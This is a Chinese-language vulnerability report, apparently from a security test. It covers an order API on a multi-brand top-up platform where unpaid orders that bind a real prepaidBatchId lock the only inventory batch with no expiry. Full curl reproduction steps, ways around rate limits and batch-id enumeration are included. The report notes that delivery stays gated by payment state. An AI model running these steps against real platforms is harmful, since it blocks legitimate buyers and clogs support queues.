# 未付款订单占用真实库存批次（prepaidBatchId 无付款门槛锁卡）＋交付门按付款状态硬门禁

## 一句话结论

平台把「绑定真实库存批次」与「付款」解耦：`POST /api/orders` 只要在 body 里带一个真实 `prepaidBatchId`，即使订单处于 `pending_payment`、未付任何款，也会立刻把该批次库存从 `availableCount=1` 扣为 `0`。随后：

- 其他人再买同批次 → 409 `INVENTORY_CONFLICT`「兑换码库存不足」；
- 订单过了 `paymentExpireAt` **不自动回收**，批次库存仍为空；
- 调用 `paid-claim` 把订单推进到 `pending_confirm`（「已付款·等待确认」）后，`prepaidBatchId` 仍保持占用且**持久落库**（跨 99 分钟、跨过期点仍在全量订单视图回显），`redeemCode` 为空、交付门关闭。

⇒ 零成本未付款单可长期锁死整站唯一真实库存，并污染对账与客服人工确认队列。本轮未取得交付物，故定 medium。

## 适用指纹

- 自研多品牌代充平台：`api.<平台域>` 统一后端 + 多个白标站点前端；
- 接口族：`/api/orders`、`/api/orders/{orderNo}/{fiat-intent,paid-claim}`、`/api/prepaid/batches?listingId=LIST-xxxxx`、`/api/orders/{orderNo}/prepaid-cards/reveal`、`/api/orders/{orderNo}/deliveries/reveal`；
- 请求头：`X-Site-Host: <SITE>`、`X-Site-Assertion: <匿名取得>`、`X-Order-Lookup-Token: <lookupToken>`；
- 建单必填：6 位数字 `password`、`sku` 占位符（如 `SKU-WARRANTY`）、`device`（"pc"/"h5"）、商品标识（`<SITE>-web/<LIST-xxxxx>`）、`idempotencyKey`。

## 前置条件

1. 匿名取站点凭证：

```bash
API='https://api.<平台域>'; SITE='<站点域名>'
ASSERT=$(curl -sS --noproxy '*' "$API/api/content/site?host=$SITE" \
  | python3 -c 'import sys,json;print(json.load(sys.stdin)["data"]["siteAssertion"])')
```

   该 assertion 是 Host 声明型 HMAC（约 600s 有效，不绑会话/IP/客户端），可无限匿名领取。
2. 找一个真实在售 `listingId` 及其下真实批次：`GET /api/prepaid/batches?listingId=LIST-xxxxx`，记录 `id` 与 `availableCount`。
3. 建单有频控（过密 429「下单过于频繁」），请求间隔 ≥3–7s；`/api/prepaid/batches` 连续查询第 8 次起会 429，可改走 nohost 通道（省略 `X-Site-Host` 与 assertion）继续；`curl --noproxy '*'` 直连（走代理会改写响应）。

## 复现步骤

### 0) 基线：批次有库存

```bash
curl -sS --noproxy '*' "$API/api/prepaid/batches?listingId=LIST-000022" \
  -H "X-Site-Host: $SITE" -H "X-Site-Assertion: $ASSERT"
# 200 {"success":true,"data":{"batches":[{"availableCount":1,"id":3,
#   "listingId":"LIST-000022","productName":"<商品名>","status":"active"}]}}
```

### 1) 零付款建单并绑定批次

```bash
curl -sS --noproxy '*' -X POST "$API/api/orders" \
  -H 'Content-Type: application/json' \
  -H "X-Site-Host: $SITE" -H "X-Site-Assertion: $ASSERT" \
  -H "Origin: https://$SITE" \
  --data '{"email":"<自有邮箱>","password":"<6位数字>","sku":"SKU-WARRANTY",
    "quantity":1,"prepaidBatchId":3,"device":"pc",
    "商品标识":"<SITE>-web/LIST-000022",
    "locale":"zh-CN","idempotencyKey":"<uuid>"}'
# 201 {"success":true,"data":{"order":{
#   "prepaidBatchId":3,"orderNo":"YLJ...","status":"pending_payment",
#   "unitPrice":"¥139","payableAmount":"¥139",
#   "redeemCode":"LIGHT-....","lookupToken":"<12位hex>"}}}
```

判据：响应里 `prepaidBatchId` 等于基线批次 id，`status=pending_payment`（未付款）。

### 2) 库存被锁死

```bash
curl -sS --noproxy '*' "$API/api/prepaid/batches?listingId=LIST-000022" \
  -H "X-Site-Host: $SITE" -H "X-Site-Assertion: $ASSERT"
# 200 {"success":true,"data":{"batches":[]}}   ← availableCount 1→0

# 另一账号/另一订单再买同批次
# → 409 {"success":false,"error":{"code":"INVENTORY_CONFLICT","message":"兑换码库存不足"}}
```

### 3) 绑定持久性（核心新增证据）

```bash
curl -sS --noproxy '*' "$API/api/orders/<orderNo>" \
  -H "X-Site-Host: $SITE" -H "X-Site-Assertion: $ASSERT" \
  -H "X-Order-Lookup-Token: <lookupToken>"
```

判据（200 / 约 1937B / 42 字段）：

- `status=pending_confirm`、`statusTime=paidClaimedAt`；
- `prepaidBatchId=3` 原样回显；
- `redeemCode=""`（空串）、`deliveryType=recharge`、履约信息字段为 `null`；
- 对字段名做 `card/batch/reveal/redeem/credential/account` 全扫描，仅命中 `prepaidBatchId` 与空 `redeemCode`，**无任何凭据类字段**。

跨 99 分钟后、且 `paymentExpireAt`（2026-11-12 03:55:58）已过，用 `?lite=1` 复查：`status=pending_confirm`、`prepaidBatchId=3`、`redeemCode=""`、批次绑定未回收。

⇒ `prepaidBatchId` 是真实写入面，不是下单瞬时字段；「绑定生效」与「交付不下发」同时成立。

### 4) 交付门判据（决定定级，必须做）

```bash
# 原兑换码订单领取口
curl -sS --noproxy '*' -X POST "$API/api/orders/<orderNo>/prepaid-cards/reveal" \
  -H 'Content-Type: application/json' -H "X-Site-Host: $SITE" \
  -H "X-Site-Assertion: $ASSERT" -H "X-Order-Lookup-Token: <lookupToken>" --data '{}'
# 409 {"success":false,"error":{"code":"FULFILLMENT_CONFLICT",
#      "message":"原兑换码订单当前不可兑换或领取，请联系客服核对。"}}

# 交付内容领取口
curl -sS --noproxy '*' -X POST "$API/api/orders/<orderNo>/deliveries/reveal" \
  -H 'Content-Type: application/json' -H "X-Site-Host: $SITE" \
  -H "X-Site-Assertion: $ASSERT" -H "X-Order-Lookup-Token: <lookupToken>" --data '{}'
# 404 {"success":false,"error":{"code":"CONTENT_NOT_FOUND",
#      "message":"该订单暂无可领取的交付内容。"}}
```

路由真实性对照（排除假阴性）：

- 裸路径 `POST /api/prepaid-cards/reveal` → Go 18B「404 page not found」（路由未注册）；
- 嵌套路由无 token → 401 `ORDER_TOKEN_REQUIRED`；错误 token 逐字节同响应；
- 正确 token 打无批次 `pending_confirm` 单 → 业务层 404「该订单没有充值兑换码」。

前端 bundle 硬逻辑（3 处一致）：

```js
if (e.prepaidBatchId) {
  let t = ["pending_ship","shipped","charging","completed"].includes(e.status);
  return { visible: !0, disabled: !t, canReveal: t, ... }
}
// 另一处 reveal 守卫：if (!t.prepaidBatchId || "voided" === t.status) return null;
// 随后仍是 if (s || !h || !f) return，f 同为上述四状态集合
```

⇒ `canReveal` 只由付款后状态决定，与 `prepaidBatchId` 是否存在无关；交付门是「payment 状态依赖」而非「batch 绑定依赖」。**绑批不等于能取货，「未付款获取兑换凭证」在 pending_* 阶段不成立。**

### 5) 全站库存面（危害量化）

逐 listing 查 `/api/prepaid/batches?listingId=LIST-xxxxx`：18 个 listing（with-host 11 个 + nohost 通道 7 个）全部 `200 / 38B {"success":true,"data":{"batches":[]}}`。唯一历史真实批次 id=3（LIST-000022 / Grok Plus 月付 ¥139）`availableCount` 1→0 后，19:30 与 23:34:39 两次复查均未回补。⇒ 全站无 `availableCount≥1` 的活跃批次，正常买家无库存可买。

## 判据（五条同时成立）

1. 建单 201、`order.prepaidBatchId` 等于基线批次 id、`status=pending_payment`；
2. 同一 listing 复查 `batches` 为空（`availableCount` 由 1→0），他人同批次下单 409「兑换码库存不足」；
3. 不付款、超过 `paymentExpireAt` 后库存仍不恢复，且全量订单视图 `prepaidBatchId` 仍原样回显（持久落库）；
4. 交付侧 `prepaid-cards/reveal` → 409 `FULFILLMENT_CONFLICT`、`deliveries/reveal` → 404 `CONTENT_NOT_FOUND`、`redeemCode` 为空、无任何凭据类字段；
5. 前端 bundle `canReveal` 仅由 `status ∈ {pending_ship,shipped,charging,completed}` 决定 ⇒ 不得把批绑定当作可交付证据。

## 批次 id 枚举旁证（信息侧面）

| `prepaidBatchId` 取值 | 响应 | 含义 |
|---|---|---|
| 不存在的 id | 404 `CONTENT_NOT_FOUND`「未找到兑换码记录」 | 批次不存在 |
| 存在但状态不符 | 409「兑换码状态已变化，请刷新后核对」 | 批次存在但不可用 |

⇒ 404/409 差异可用于区分批次是否存在（低带宽信息侧面）。

## 失败时的常见原因

| 现象 | 原因 |
|---|---|
| 401 SITE_ASSERTION_REQUIRED | 缺 `X-Site-Host`/`X-Site-Assertion`，或 assertion 过期（~600s） |
| 400 INVALID_INPUT「下单设备信息缺失」 | 缺 `device`（"pc"/"h5"） |
| 400「查询密码必须为 6 位数字」 | `password` 不是 6 位数字 |
| 429「下单过于频繁」 | 间隔过短，拉长到 ≥3–7s |
| 409「兑换码库存不足」 | 该批次已被占满（换 listing/批次做基线） |
| 404「未找到兑换码记录」 | `prepaidBatchId` 不存在 |
| 409 `FULFILLMENT_CONFLICT` | 订单付款状态未达放行态（不是路由/批次问题，别误判为绕过失败） |
| 404 `CONTENT_NOT_FOUND` | 该订单无可领取交付内容（pending_* 常态） |
| 裸路径「404 page not found」 | 路由未注册，必须打订单嵌套路由 `/api/orders/{orderNo}/...` |
| 000 / TLS | 走代理，改 `--noproxy '*'` |

## 影响边界（不超卖）

- 已证实：未付款建单即扣真实库存、超时不回收、paid-claim 后仍不释放、批次 id 可差分枚举、`prepaidBatchId` 跨 99 分钟/跨 `paymentExpireAt` 持久落库、全站 18 个 listing 无活跃批次。
- 已证否：未付款取卡（`redeemCode` 恒空、两个 reveal 均失败）；「批绑定解锁交付」（前端 canReveal 逻辑证明只依赖付款后状态）；未实际付款；未枚举兑换凭证；未做 DoS。
- 结论定位：**零成本锁库存 + 对账/客服队列污染**，不是已取货或资金损失。若后续发现「超时后批次被后台手工释放前可被抢兑」或「paid-claim 触发自动发货」，再升级定级。